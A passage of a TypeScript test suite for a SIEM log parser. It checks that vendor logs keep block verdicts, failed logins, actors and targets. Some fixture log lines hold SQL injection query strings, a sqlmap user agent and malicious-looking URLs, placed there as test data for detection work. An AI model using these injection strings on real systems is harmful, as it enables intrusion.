  // A gate keyed on shapes every audit record shares swallows other products.
  // A Delinea Secret Server "SECRET - VIEW" failure was rendered as a Venafi
  // certificate event (cn="" requester= validTo=), losing the actor, the source IP
  // and the secret name — a failed read of a production DB root credential filed
  // under a certificate-management product. JumpCloud's Directory Insights names
  // the principal initiated_by.email, so every admin-console login fell to the
  // generic parser where a FAILURE normalises identically to a SUCCESS.
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const bad: string[] = [];

  const delinea = P({ EventType: "SECRET - VIEW", Result: "Failure", SecretName: "prod-db-root",
    UserName: "jdoe", IpAddress: "203.0.113.9", FolderPath: "\\Prod\\DB", ItemId: 4471 });
  if (!delinea) bad.push("delinea: not claimed");
  else {
    if (/venafi/i.test(String(delinea.parserUsed))) bad.push("delinea: claimed by Venafi");
    if (delinea.user !== "jdoe") bad.push(`delinea: user=${delinea.user}`);
    if (delinea.sourceIp !== "203.0.113.9") bad.push(`delinea: sourceIp=${delinea.sourceIp}`);
    if (!/prod-db-root/.test(String(delinea.message))) bad.push("delinea: secret name dropped");
  }

  // Venafi must still claim a genuine certificate event.
  const venafi = P({ CertificateDN: "\\VED\\Policy\\Certs\\web01", EventName: "Certificate Renewal",
    Result: "Success", ValidTo: "2027-01-01", IssuingCA: "Corp-CA", RequestedBy: "svc_pki" });
  if (!venafi || !/venafi/i.test(String(venafi.parserUsed))) bad.push(`venafi: own record not claimed (${venafi?.parserUsed})`);

  const jcFail = P({ service: "directory", event_type: "admin_login_attempt", success: false,
    initiated_by: { email: "admin@corp.com", type: "admin" }, client_ip: "198.51.100.77" });
  const jcOk = P({ service: "directory", event_type: "admin_login_attempt", success: true,
    initiated_by: { email: "admin@corp.com", type: "admin" }, client_ip: "198.51.100.77" });
  if (!jcFail || !jcOk) bad.push("jumpcloud: not claimed");
  else {
    if (jcFail.level === jcOk.level && jcFail.action === jcOk.action) {
      bad.push(`jumpcloud: failure and success identical (level=${jcFail.level} action=${jcFail.action})`);
    }
    if (jcFail.user !== "admin@corp.com") bad.push(`jumpcloud: user=${jcFail.user} (initiated_by.email dropped)`);
  }

  ok(bad.length === 0,
    `PAM/vault records reach their own vendor and failures stay distinguishable${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ delinea / venafi / jumpcloud each claim their own records");
}

// ── 2k. A BLOCK must never be recorded as a success ─────────────────────────
{
  console.log("\n=== blocked vs allowed: the verdict must survive ===");
  // The most dangerous thing a SIEM parser can do is record a security control's
  // BLOCK as a success. Six sources did:
  //   - Squid stored the HTTP METHOD as the action, so a TCP_DENIED CONNECT to a
  //     malicious host read action="CONNECT" and an allowed GET read action="GET".
  //   - Salesforce's SUCCESS sentinel is the string "LOGIN_NO_ERROR", which
  //     contains "ERROR", so a substring test classified every SUCCESSFUL login as
  //     a failure — and success and failure both came out warn/deny.
  //   - GCP Cloud Armor (enforcedSecurityPolicy.outcome) and Firewall Rules
  //     Logging (jsonPayload.disposition) state the verdict outside protoPayload;
  //     neither was read, so a WAF block was byte-identical to the request beside it.
  //   - auditd SYSCALL success=no was identical to success=yes.
  const P = (x: any) => { try { return parseLogLine(typeof x === "string" ? x : JSON.stringify(x)) as any; } catch { return null; } };
  const bad: string[] = [];
  const pair = (name: string, denied: any, allowed: any) => {
    const d = P(denied), a = P(allowed);
    if (!d || !a) { bad.push(`${name}: not claimed`); return; }
    if (d.action === a.action && d.level === a.level) {
      bad.push(`${name}: block and allow identical (action=${d.action} level=${d.level})`);
      return;
    }
    if (!/block|deny|denied|fail/i.test(String(d.action)) && d.level === "info") {
      bad.push(`${name}: the BLOCK reads as action=${d.action} level=${d.level}`);
    }
  };

  pair("squid",
    '1753869600.123 123 203.0.113.44 TCP_DENIED/403 3897 CONNECT evil.example.com:443 jdoe HIER_NONE/- text/html',
    '1753869600.123 123 203.0.113.44 TCP_MISS/200 3897 GET http://good.example.com/a jdoe DIRECT/93.184.216.34 text/html');

  pair("gcp cloud armor",
    { logName: "projects/p/logs/requests", httpRequest: { requestMethod: "GET", requestUrl: "https://x/", status: 403, remoteIp: "203.0.113.9" },
      jsonPayload: { enforcedSecurityPolicy: { name: "waf-policy", outcome: "DENY" } } },
    { logName: "projects/p/logs/requests", httpRequest: { requestMethod: "GET", requestUrl: "https://x/", status: 200, remoteIp: "203.0.113.9" },
      jsonPayload: { enforcedSecurityPolicy: { name: "waf-policy", outcome: "ACCEPT" } } });

  pair("gcp firewall rules",
    { logName: "projects/p/logs/compute.googleapis.com%2Ffirewall",
      jsonPayload: { disposition: "DENIED", connection: { src_ip: "203.0.113.9", dest_ip: "10.0.0.5", dest_port: 22, protocol: 6 } } },
    { logName: "projects/p/logs/compute.googleapis.com%2Ffirewall",
      jsonPayload: { disposition: "ALLOWED", connection: { src_ip: "203.0.113.9", dest_ip: "10.0.0.5", dest_port: 22, protocol: 6 } } });

  pair("auditd syscall",
    'type=SYSCALL msg=audit(1753869600.123:456): arch=c000003e syscall=59 success=no exit=-13 auid=1000 uid=1000 comm="bash" exe="/bin/bash" key="exec-watch"',
    'type=SYSCALL msg=audit(1753869600.123:457): arch=c000003e syscall=59 success=yes exit=0 auid=1000 uid=1000 comm="bash" exe="/bin/bash" key="exec-watch"');

  // Salesforce is the inverse case: the SUCCESS must not be reported as a block.
  const sfOk = P({ EVENT_TYPE: "Login", USER_ID: "005xx", LOGIN_STATUS: "LOGIN_NO_ERROR",
    CLIENT_IP: "203.0.113.9", USER_NAME: "jdoe@corp.com" });
  const sfBad = P({ EVENT_TYPE: "Login", USER_ID: "005xx", LOGIN_STATUS: "LOGIN_ERROR_INVALID_PASSWORD",
    CLIENT_IP: "203.0.113.9", USER_NAME: "jdoe@corp.com" });
  if (!sfOk || !sfBad) bad.push("salesforce: not claimed");
  else {
    if (sfOk.action !== "allow" || sfOk.level !== "info") bad.push(`salesforce: a SUCCESSFUL login reads action=${sfOk.action} level=${sfOk.level}`);
    if (sfBad.action !== "deny" && sfBad.action !== "block") bad.push(`salesforce: a FAILED login reads action=${sfBad.action}`);
  }

  // The GCP verdict is worthless without the client to pivot to.
  const armor = P({ logName: "projects/p/logs/requests",
    httpRequest: { requestMethod: "GET", requestUrl: "https://x/", status: 403, remoteIp: "203.0.113.9" },
    jsonPayload: { enforcedSecurityPolicy: { name: "waf-policy", outcome: "DENY" } } });
  if (armor && armor.sourceIp !== "203.0.113.9") bad.push(`gcp cloud armor: client IP dropped (${armor.sourceIp})`);

  ok(bad.length === 0,
    `a blocked request is never recorded as a success${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ squid / gcp-armor / gcp-firewall / auditd / salesforce: verdict preserved");
}

// ── 2l. Structural shadowing: the specific parser must actually run ─────────
{
  console.log("\n=== shadowed specialists: k8s subresource, zscaler web, azure NSG ===");
  // A broad parser defined earlier claims the line and the specific one never runs.
  //   - k8s audit dropped objectRef.subresource, so `kubectl exec` into a production
  //     pod (verb=create on pods/EXEC) was byte-identical to creating a pod, and
  //     impersonatedUser was never surfaced — a call authorised as system:masters
  //     showed only the human's name.
  //   - Zscaler's NSS envelope branch read only the FIREWALL feed's key names and
  //     returned unconditionally, so every WEB record lost its client IP, URL and
  //     threat name; the message was a skeleton ("Blocked  : → : rule=").
  //   - An NSG flow record carries resourceId + category, so parseAzureLog claimed
  //     it and emitted an EMPTY message — no addresses, no ports, no ALLOW/DENY.
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const bad: string[] = [];

  const k8sExec = P({ kind: "Event", apiVersion: "audit.k8s.io/v1", verb: "create",
    user: { username: "system:serviceaccount:prod:deployer" }, sourceIPs: ["10.0.0.9"],
    objectRef: { resource: "pods", subresource: "exec", namespace: "prod", name: "web-0" },
    responseStatus: { code: 201 } });
  const k8sGet = P({ kind: "Event", apiVersion: "audit.k8s.io/v1", verb: "get",
    user: { username: "system:serviceaccount:prod:deployer" }, sourceIPs: ["10.0.0.9"],
    objectRef: { resource: "pods", namespace: "prod", name: "web-0" }, responseStatus: { code: 200 } });
  if (!k8sExec || !k8sGet) bad.push("k8s: not claimed");
  else {
    if (!/exec/.test(String(k8sExec.message))) bad.push("k8s: subresource dropped — exec looks like a pod create");
    if (!/ns=prod/.test(String(k8sExec.message))) bad.push("k8s: namespace dropped");
    if (String(k8sExec.action) === String(k8sGet.action)) bad.push(`k8s: exec and get share action=${k8sExec.action}`);
    // A service-account principal must survive intact, not be split at the colon.
    if (k8sExec.user !== "system:serviceaccount:prod:deployer") bad.push(`k8s: SA principal mangled (${k8sExec.user})`);
  }
  const k8sImp = P({ kind: "Event", apiVersion: "audit.k8s.io/v1", verb: "create",
    user: { username: "jdoe@corp.com" }, sourceIPs: ["10.0.0.9"],
    impersonatedUser: { username: "system:admin", groups: ["system:masters"] },
    objectRef: { resource: "secrets", namespace: "kube-system", name: "root-token" },
    responseStatus: { code: 201 } });
  if (!k8sImp) bad.push("k8s impersonation: not claimed");
  else {
    if (!/system:admin/.test(String(k8sImp.message))) bad.push("k8s: impersonatedUser invisible");
    if (k8sImp.user !== "jdoe@corp.com") bad.push("k8s: the originating principal must stay on `user`");
  }

  const zs = P({ sourcetype: "zscalernss-web", event: { datetime: "2026-03-20 08:15:22",
    action: "Blocked", threatname: "EICAR_Test_File", ClientIP: "203.0.113.44", serverip: "198.51.100.77",
    status: "403", user: "jdoe@example.com", url: "evil.example.com/payload.exe?id=1" } });
  if (!zs) bad.push("zscaler: not claimed");
  else {
    if (zs.sourceIp !== "203.0.113.44") bad.push(`zscaler web: client IP dropped (${zs.sourceIp})`);
    if (!/payload\.exe/.test(String(zs.message))) bad.push("zscaler web: URL dropped");
    if (!/EICAR/.test(String(zs.message))) bad.push("zscaler web: threat name dropped");
  }

  const nsgRec = { category: "NetworkSecurityGroupFlowEvent", time: "2026-07-30T10:00:00Z",
    resourceId: "/SUBSCRIPTIONS/x/RESOURCEGROUPS/rg/PROVIDERS/MICROSOFT.NETWORK/NETWORKSECURITYGROUPS/NSG1",
    properties: { Version: 2, flows: [{ rule: "UserRule-DenyAll",
      flows: [{ mac: "00", flowTuples: ["1753869600,203.0.113.9,10.0.0.5,44321,22,T,I,D,B,,,,"] }] }] } };
  for (const [label, doc] of [["bare", nsgRec], ["records[] envelope", { records: [nsgRec] }]] as [string, any][]) {
    const r = P(doc);
    if (!r) { bad.push(`nsg ${label}: not claimed`); continue; }
    if (r.sourceIp !== "203.0.113.9" || r.destinationIp !== "10.0.0.5" || r.port !== 22) {
      bad.push(`nsg ${label}: 5-tuple lost (${r.sourceIp} -> ${r.destinationIp}:${r.port})`);
    }
    if (!/block|deny/i.test(String(r.action))) bad.push(`nsg ${label}: DENY decision lost (action=${r.action})`);
  }

  ok(bad.length === 0,
    `shadowed specialists run and keep their payload${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ k8s-audit / zscaler-web / azure-nsg reach their own parser");
}

// ── 2m. Cloud audit: the OTHER party must survive ───────────────────────────
{
  console.log("\n=== cloud audit: target principal, cross-account hop, k8s actor ===");
  // `user` carries the ACTOR. The TARGET of an identity mutation was dropped, so
  // CreateAccessKey for a backdoor principal looked identical to a user rotating
  // their own key, and a cross-account AssumeRole into a DIFFERENT account — a
  // lateral-movement primitive — showed only the caller. GuardDuty's EKS findings
  // use a third action shape that was never read, so an anonymous Kubernetes API
  // call listing secrets arrived with no actor, no source IP and no cluster.
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const bad: string[] = [];

  const ak = P({ eventSource: "iam.amazonaws.com", eventName: "CreateAccessKey", awsRegion: "us-east-1",
    sourceIPAddress: "203.0.113.9",
    userIdentity: { type: "IAMUser", userName: "jdoe", arn: "arn:aws:iam::111122223333:user/jdoe", accountId: "111122223333" },
    requestParameters: { userName: "backdoor-svc" } });
  if (!ak) bad.push("CreateAccessKey: not claimed");
  else {
    if (ak.user !== "jdoe") bad.push(`CreateAccessKey: actor lost (${ak.user})`);
    if (!/backdoor-svc/.test(String(ak.message))) bad.push("CreateAccessKey: TARGET principal dropped");
  }

  const ar = P({ eventSource: "sts.amazonaws.com", eventName: "AssumeRole", awsRegion: "us-east-1",
    sourceIPAddress: "203.0.113.9",
    userIdentity: { type: "AssumedRole", accountId: "111122223333", arn: "arn:aws:sts::111122223333:assumed-role/Admin/s" },
    requestParameters: { roleArn: "arn:aws:iam::444455556666:role/CrossAccount", roleSessionName: "attacker" } });
  if (!ar) bad.push("AssumeRole: not claimed");
  else {
    if (!/444455556666/.test(String(ar.message))) bad.push("AssumeRole: target role in the other account dropped");
    if (!/crossAccount/.test(String(ar.message))) bad.push("AssumeRole: the cross-account hop is not flagged");
  }
  // A SAME-account assumption must NOT be flagged as cross-account.
  const arSame = P({ eventSource: "sts.amazonaws.com", eventName: "AssumeRole", awsRegion: "us-east-1",
    sourceIPAddress: "10.0.0.5", userIdentity: { type: "IAMUser", userName: "svc", accountId: "111122223333" },
    requestParameters: { roleArn: "arn:aws:iam::111122223333:role/AppRole" } });
  if (arSame && /crossAccount/.test(String(arSame.message))) bad.push("AssumeRole: same-account hop falsely flagged cross-account");

  const gd = P({ schemaVersion: "2.0", id: "gd-1", type: "Discovery:Kubernetes/SuccessfulAnonymousAccess",
    severity: 5, accountId: "111122223333",
    resource: { resourceType: "EKSCluster", eksClusterDetails: { name: "prod-cluster" },
      kubernetesDetails: { kubernetesUserDetails: { username: "system:anonymous", groups: ["system:unauthenticated"] },
        kubernetesWorkloadDetails: { namespace: "kube-system" } } },
    service: { action: { actionType: "KUBERNETES_API_CALL",
      kubernetesApiCallAction: { remoteIpDetails: { ipAddressV4: "203.0.113.9" }, requestUri: "/api/v1/secrets", verb: "list" } } },
    createdAt: "2026-07-30T10:00:00Z" });
  if (!gd) bad.push("guardduty EKS: not claimed");
  else {
    if (gd.sourceIp !== "203.0.113.9") bad.push(`guardduty EKS: remote IP dropped (${gd.sourceIp})`);
    if (gd.user !== "system:anonymous") bad.push(`guardduty EKS: actor dropped (${gd.user})`);
    if (!/prod-cluster/.test(String(gd.message))) bad.push("guardduty EKS: cluster dropped");
  }

  ok(bad.length === 0,
    `cloud audit keeps the other party${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ cloudtrail target/cross-account and guardduty EKS actor preserved");
}

// ── 2n. Database: a failed logon must differ from a successful one ──────────
{
  console.log("\n=== database: auth failures distinguishable, statement preserved ===");
  // Oracle's STATUS is the return code (0 = success, 1017 = invalid credentials)
  // and was never read, so a FAILED SYSDBA logon — the highest-privilege account
  // in the database — was byte-identical to a successful one. MySQL's audit plugin
  // nests status under connection_data, not connection, so `status` was always
  // undefined and every record rendered "status=0". MongoDB read users[0], which is
  // EMPTY on a failed auth (no user was established), so two different sprayed
  // usernames produced identical events. PostgreSQL csvlog is CSV, not the
  // "SEVERITY: message" stderr shape, so the gate's colon requirement excluded the
  // entire format — including every FATAL authentication failure.
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };
  const J = (o: any) => P(JSON.stringify(o));

  const oraBase = "Mon Jul 30 10:00:00 2026 +00:00\nACTION :[7] 'CONNECT'\nDATABASE USER:[3] 'SYS'\n"
    + "PRIVILEGE :[6] 'SYSDBA'\nCLIENT USER:[6] 'oracle'\n";
  const oraFail = P(oraBase + "STATUS:[5] '1017'\nCLIENT ADDRESS:[20] '(ADDRESS=(PROTOCOL=tcp)(HOST=203.0.113.9)(PORT=51515))'");
  const oraOk = P(oraBase + "STATUS:[1] '0'\nCLIENT ADDRESS:[20] '(ADDRESS=(PROTOCOL=tcp)(HOST=203.0.113.9)(PORT=51515))'");
  if (!oraFail || !oraOk) bad.push("oracle: not claimed");
  else {
    if (oraFail.level === oraOk.level && oraFail.action === oraOk.action) bad.push("oracle: SYSDBA failure identical to success");
    if (!/1017/.test(String(oraFail.message))) bad.push("oracle: the ORA return code is not surfaced");
    if (!/SYSDBA/.test(String(oraFail.message))) bad.push("oracle: PRIVILEGE dropped");
  }

  const myFail = J({ timestamp: "2026-07-30 10:00:00", class: "connection", event: "connect",
    account: { user: "root", host: "203.0.113.9" }, login: { user: "root", ip: "203.0.113.9" },
    connection_data: { connection_type: "tcp/ip", status: 1045, db: "mysql" } });
  const myOk = J({ timestamp: "2026-07-30 10:00:00", class: "connection", event: "connect",
    account: { user: "root", host: "10.0.0.5" }, login: { user: "root", ip: "10.0.0.5" },
    connection_data: { connection_type: "tcp/ip", status: 0, db: "mysql" } });
  if (!myFail || !myOk) bad.push("mysql: not claimed");
  else {
    if (myFail.level === myOk.level && myFail.action === myOk.action) bad.push("mysql: failed root login identical to success");
    if (myFail.sourceIp !== "203.0.113.9") bad.push(`mysql: client IP dropped (${myFail.sourceIp})`);
  }

  const mgA = J({ atype: "authenticate", ts: { $date: "2026-07-30T10:00:00.000Z" },
    remote: { ip: "203.0.113.9", port: 51515 }, users: [], roles: [],
    param: { user: "admin", db: "admin", mechanism: "SCRAM-SHA-256" }, result: 18 });
  const mgB = J({ atype: "authenticate", ts: { $date: "2026-07-30T10:00:01.000Z" },
    remote: { ip: "203.0.113.9", port: 51516 }, users: [], roles: [],
    param: { user: "backup", db: "admin", mechanism: "SCRAM-SHA-256" }, result: 18 });
  if (!mgA || !mgB) bad.push("mongodb: not claimed");
  else {
    if (mgA.user === mgB.user) bad.push("mongodb: two different sprayed usernames produce the same user");
    if (mgA.user !== "admin") bad.push(`mongodb: attempted principal dropped (${mgA.user})`);
  }

  // Real csvlog: session_id and session_line_num are SEPARATE columns, and the
  // statement column contains commas and doubled quotes.
  const pgFatal = P('2026-07-30 10:00:00.123 UTC,"postgres","appdb",4242,"203.0.113.9:51515",65a1b2c3.1092,1,'
    + '"authentication",2026-07-30 10:00:00 UTC,3/0,0,FATAL,28P01,'
    + '"password authentication failed for user ""postgres""",,,,,,,,,"psql","client backend",,0');
  if (!pgFatal) bad.push("postgres csvlog: not claimed");
  else {
    if (String(pgFatal.parserUsed) === "raw") bad.push("postgres csvlog: FATAL auth failure falls through to raw");
    if (pgFatal.user !== "postgres") bad.push(`postgres csvlog: user dropped (${pgFatal.user})`);
    if (pgFatal.sourceIp !== "203.0.113.9") bad.push(`postgres csvlog: client IP dropped (${pgFatal.sourceIp})`);
    if (!/28P01/.test(String(pgFatal.message))) bad.push("postgres csvlog: sqlstate dropped");
  }
  // The statement is what data-exfil and injection rules match on, and it contains
  // commas — splitting the row naively corrupts it.
  const pgStmt = P('2026-07-30 10:00:05.456 UTC,"appuser","appdb",4243,"10.0.0.5:51516",65a1b2c3.1093,2,'
    + '"idle",2026-07-30 10:00:05 UTC,4/0,0,LOG,00000,'
    + '"statement: SELECT * FROM customers WHERE ssn = \'\'123-45-6789\'\'",,,,,,,,,"psql","client backend",,0');
  if (pgStmt && !/SELECT \* FROM customers/.test(String(pgStmt.message))) {
    bad.push("postgres csvlog: the statement text is lost or corrupted by CSV splitting");
  }

  ok(bad.length === 0,
    `database auth failures differ from successes and statements survive${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ oracle / mysql / mongodb / postgres-csvlog keep the outcome and the principal");
}

// ── 2o. Mail/DLP: a blocked message must differ from a delivered one ────────
{
  console.log("\n=== mail/DLP: verdict, payload and every recipient ===");
  // Mimecast tested `route` (inbound/outbound — a DIRECTION) before `status`, so
  // with route present a policy-HELD message was byte-identical to a delivered one.
  // Proofpoint never read malwareScore, so a message TAP blocked as MALWARE was
  // `info` while a spammy newsletter was `warn`, and recipient[] was truncated to
  // element 0 — hiding the blast radius of a phishing wave. A bare IncidentId let
  // the EDR parser claim Microsoft 365 DlpRuleMatch records, discarding the policy,
  // the rule, the sensitive-information type and the external recipient.
  const J = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const bad: string[] = [];

  const held = J({ route: "inbound", status: "held", senderAddress: "attacker@evil.com",
    recipientAddress: "jdoe@corp.com", subject: "Payroll update", policy: "Attachment Protect" });
  const deliv = J({ route: "inbound", status: "delivered", senderAddress: "news@vendor.com",
    recipientAddress: "jdoe@corp.com", subject: "Newsletter" });
  if (!held || !deliv) bad.push("mimecast: not claimed");
  else if (held.level === deliv.level && held.action === deliv.action) {
    bad.push(`mimecast: held and delivered identical (level=${held.level} action=${held.action})`);
  }

  const pp = J({ GUID: "aaaa", sender: "attacker@evil.com",
    recipient: ["jdoe@corp.com", "asmith@corp.com"], subject: "Wire transfer",
    malwareScore: 100, phishScore: 0, spamScore: 20,
    threatsInfoMap: [{ threatType: "attachment", classification: "malware", threat: "EICAR" }],
    senderIP: "203.0.113.9" });
  if (!pp) bad.push("proofpoint: not claimed");
  else {
    if (pp.level === "info") bad.push("proofpoint: a MALWARE-blocked message is still info");
    if (!/asmith@corp\.com/.test(String(pp.message))) bad.push("proofpoint: recipients truncated to element 0");
    if (!/malware=100/.test(String(pp.message))) bad.push("proofpoint: malwareScore not surfaced");
  }
  // …and a benign message must NOT be escalated by the same change.
  const ppOk = J({ GUID: "bbbb", sender: "news@vendor.com", recipient: ["jdoe@corp.com"],
    subject: "Newsletter", malwareScore: 0, phishScore: 0, spamScore: 10, senderIP: "198.51.100.7" });
  if (ppOk && ppOk.level !== "info") bad.push(`proofpoint: a clean message escalated to ${ppOk.level}`);

  const dlp = J({ CreationTime: "2026-07-30T10:00:00", Id: "aaaa", Operation: "DlpRuleMatch",
    Workload: "Exchange", UserId: "jdoe@corp.com", IncidentId: "12345678-aaaa",
    PolicyDetails: [{ PolicyName: "PII - SSN", Rules: [{ RuleName: "US SSN found",
      Actions: ["BlockAccess"], Severity: "High",
      ConditionsMatched: { SensitiveInformation: [{ SensitiveInformationTypeName: "U.S. Social Security Number (SSN)", Count: 42 }] } }] }],
    ExchangeMetaData: { From: "jdoe@corp.com", Subject: "Q3 customer list", To: ["outside@gmail.com"] } });
  if (!dlp) bad.push("m365 DLP: not claimed");
  else {
    if (/defender/i.test(String(dlp.parserUsed))) bad.push("m365 DLP: claimed by the EDR parser on a bare IncidentId");
    if (!/PII - SSN/.test(String(dlp.message))) bad.push("m365 DLP: policy name dropped");
    if (!/BlockAccess/.test(String(dlp.message))) bad.push("m365 DLP: the enforcement action dropped");
    if (!/outside@gmail\.com/.test(String(dlp.message))) bad.push("m365 DLP: the external recipient dropped");
    if (dlp.level === "info") bad.push("m365 DLP: a BlockAccess rule match is still info");
  }
  // A real Defender alert must still reach the Defender parser.
  const mde = J({ AlertId: "da637", Title: "Suspicious process", Severity: "High",
    DeviceName: "ws01", Category: "Malware" });
  if (mde && !/defender/i.test(String(mde.parserUsed))) bad.push(`defender: own alert lost (${mde.parserUsed})`);

  ok(bad.length === 0,
    `mail/DLP keeps the verdict, the payload and every recipient${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ mimecast / proofpoint / m365-dlp keep verdict and payload; defender keeps its own");
}

// ── 2p. Web proxy: the request and the verdict must both survive ────────────
{
  console.log("\n=== web proxy: URL with query string, status, verdict ===");
  // Blue Coat's default layout is POSITIONAL ELFF, and none of it was read: the URL
  // was hunted for with a regex that cannot match, because ELFF splits it across
  // cs-uri-scheme / cs-host / cs-uri-path / cs-uri-query. Status, method and the
  // entire QUERY STRING — where SQLi, XSS and traversal actually appear — were
  // dropped, and the verdict came from a keyword scan that matched "OBSERVED", a
  // monitoring disposition, so a 403 TCP_DENIED was byte-identical to a 200.
  // Envoy/Istio access JSON carries no vendor tag, so it fell to the generic
  // parser. Cloudflare read ClientRequestPath, discarding the query. Apache CLF
  // writes "-" for bytes on HEAD / 304 / 204, which the parser refused entirely.
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };

  const bcDeny = P('2026-03-20 08:15:22 120 203.0.113.44 jdoe - - OBSERVED "Malicious Sources/Malnets" - 403 '
    + 'TCP_DENIED GET application/octet-stream http www.evil.com 80 /download/payload.exe id=1%27+UNION+SELECT '
    + 'exe "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" 10.0.0.2 5120 812 -');
  const bcOk = P('2026-03-20 08:16:00 45 10.0.0.9 jdoe - - OBSERVED "Business" - 200 '
    + 'TCP_NC_MISS GET text/html http www.example.com 80 /index.html - html "Mozilla/5.0" 10.0.0.2 4096 900 -');
  if (!bcDeny || !bcOk) bad.push("bluecoat: not claimed");
  else {
    if (bcDeny.level === bcOk.level && bcDeny.action === bcOk.action) bad.push("bluecoat: a 403 DENIED is identical to a 200");
    if (!/UNION\+SELECT/.test(String(bcDeny.message))) bad.push("bluecoat: the query string is dropped — web-attack rules cannot match");
    if (!/status=403/.test(String(bcDeny.message))) bad.push("bluecoat: HTTP status dropped");
    if (!/payload\.exe/.test(String(bcDeny.message))) bad.push("bluecoat: the URL path is dropped");
  }

  const envoy = P(JSON.stringify({ start_time: "2026-07-30T10:00:00.000Z", method: "POST",
    path: "/api/v1/login?next=%2Fadmin", response_code: 403, downstream_remote_address: "203.0.113.9:51515",
    upstream_host: "10.0.0.5:8080", user_agent: "sqlmap/1.7.2", authority: "api.corp.com", response_flags: "-" }));
  if (!envoy) bad.push("envoy: not claimed");
  else {
    if (envoy.sourceIp !== "203.0.113.9") bad.push(`envoy: no source IP (${envoy.sourceIp})`);
    if (!/status=403/.test(String(envoy.message))) bad.push("envoy: status dropped");
    if (!/next=%2Fadmin/.test(String(envoy.message))) bad.push("envoy: the request path/query dropped");
  }

  const cf = P(JSON.stringify({ ClientIP: "203.0.113.9", ClientRequestHost: "www.corp.com",
    ClientRequestMethod: "GET", ClientRequestURI: "/search?q=%27+OR+1%3D1--", EdgeResponseStatus: 403,
    EdgeStartTimestamp: 1753869600000000000, RayID: "aaa", Action: "block", Source: "waf" }));
  if (cf && !/OR\+1%3D1/.test(String(cf.message))) bad.push("cloudflare: the query string is discarded — the reason the WAF fired");

  // "-" bytes is legal CLF: HEAD, 304, 204, aborted requests.
  const clfDash = P('203.0.113.9 - - [30/Jul/2026:10:00:00 +0000] "HEAD /admin HTTP/1.1" 304 -');
  if (!clfDash || String(clfDash.parserUsed) === "raw") bad.push("apache CLF: a '-' bytes field is not recognised as a web log");
  else if (clfDash.sourceIp !== "203.0.113.9") bad.push("apache CLF: client IP lost on the '-' bytes form");

  ok(bad.length === 0,
    `proxy logs keep the request, the query string and the verdict${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ bluecoat / envoy / cloudflare / apache-CLF keep request and verdict");
}

// ── 2q. Remote access: the VPN login failure must name the account ──────────
{
  console.log("\n=== VPN/network: a failed remote-access login names who was targeted ===");
  // Remote access is the front door, and every shape below lost the one field an
  // investigation starts from. openvpn-server's real credential-failure lines
  // ("AUTH-PAM", "TLS Auth Error", "Auth Username/Password verification failed")
  // carry none of the tokens the dispatch gate looked for, so they fell through
  // to the raw parser: no vpn category, no action, no user. Pulse Connect Secure
  // was claimed by parseMSSQLAudit, because "Login failed" is not SQL Server
  // wording — a VPN brute-force was filed as a database event — and its native
  // format is POSITIONAL, so the username was dropped even when it did land.
  // Cisco named nobody on four different shapes (ASA 611102 "Uname:", ASA 113019
  // "Username =", NX-OS "by X on IP@pts/0", IOS AAA "for user X"), and stamped
  // 611102 at severity 6 so a rejected credential was level "info". FortiGate's
  // subtype=vpn was absent from the category map, so every SSL-VPN event —
  // including ssl-login-fail — was filed under "system".
  const bad: string[] = [];
  const P = (l: string) => { try { return parseLogLine(l) as any; } catch { return null; } };

  const ovpnPam = P("Sun Aug  3 10:15:22 2026 us=123456 203.0.113.9:51515 AUTH-PAM: BACKGROUND: "
    + "user 'jdoe' failed to authenticate: Authentication failure");
  const ovpnTls = P("Sun Aug  3 10:15:30 2026 203.0.113.9:51515 TLS Auth Error: "
    + "Auth Username/Password verification failed for peer");
  for (const [n, r] of [["AUTH-PAM", ovpnPam], ["TLS Auth Error", ovpnTls]] as [string, any][]) {
    if (!r || String(r.parserUsed) === "raw") { bad.push(`openvpn ${n}: falls through to the raw parser`); continue; }
    if (r.category !== "vpn") bad.push(`openvpn ${n}: category=${r.category}, not vpn`);
    // The documented login-failure value. The parser's raw `auth_failed` is a
    // spelling variant; normalizeAction folds it to `login_failed` (as ExQL's
    // own synonym table does for `logon_failed`), so a rule or query keyed on
    // the documented value sees a rejected VPN credential too.
    if (r.action !== "login_failed") bad.push(`openvpn ${n}: a rejected credential has action=${r.action}, not login_failed`);
    if (r.level === "info") bad.push(`openvpn ${n}: an auth failure is level info`);
  }
  if (ovpnPam && ovpnPam.user !== "jdoe") bad.push(`openvpn AUTH-PAM: the rejected account is dropped (${ovpnPam.user})`);

  const pulse = P("Aug  3 10:20:01 vpn-ive1 PulseSecure: 2026-08-03 10:20:01 - ive - [203.0.113.9] "
    + "jdoe(Users)[Employees] - Login failed using auth server LDAP-Auth (LDAP Server).");
  if (!pulse) bad.push("pulse: not claimed");
  else {
    if (String(pulse.parserUsed) !== "pulse-secure") bad.push(`pulse: claimed by ${pulse.parserUsed} — a VPN failure filed as another product`);
    if (pulse.user !== "jdoe") bad.push(`pulse: positional username dropped (${pulse.user})`);
    if (pulse.category !== "vpn") bad.push(`pulse: category=${pulse.category}`);
  }
  // The reverse guard: real SQL Server wording must still reach the MSSQL parser.
  const mssql = P("2026-08-03 10:33:00.12 Logon       Login failed for user 'sa'. Reason: "
    + "Password did not match that for the login provided. [CLIENT: 203.0.113.9]");
  if (!mssql || String(mssql.parserUsed) !== "mssql") bad.push(`mssql: a genuine SQL Server login failure no longer routes to mssql (${mssql?.parserUsed})`);

  const cisco: [string, string, string, string][] = [
